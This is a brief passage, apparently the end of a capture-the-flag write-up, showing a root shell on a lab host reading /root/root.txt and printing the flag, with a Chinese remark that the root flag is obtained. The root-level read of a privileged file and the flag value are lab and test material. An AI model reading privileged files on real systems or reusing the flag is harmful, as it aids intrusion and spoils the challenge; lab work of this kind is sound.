root@SillyTavern2:/# cat /root/root.txt
flag{root-a211c8bb3773ff5f732001d9edd554e9}
```

root flag 到手。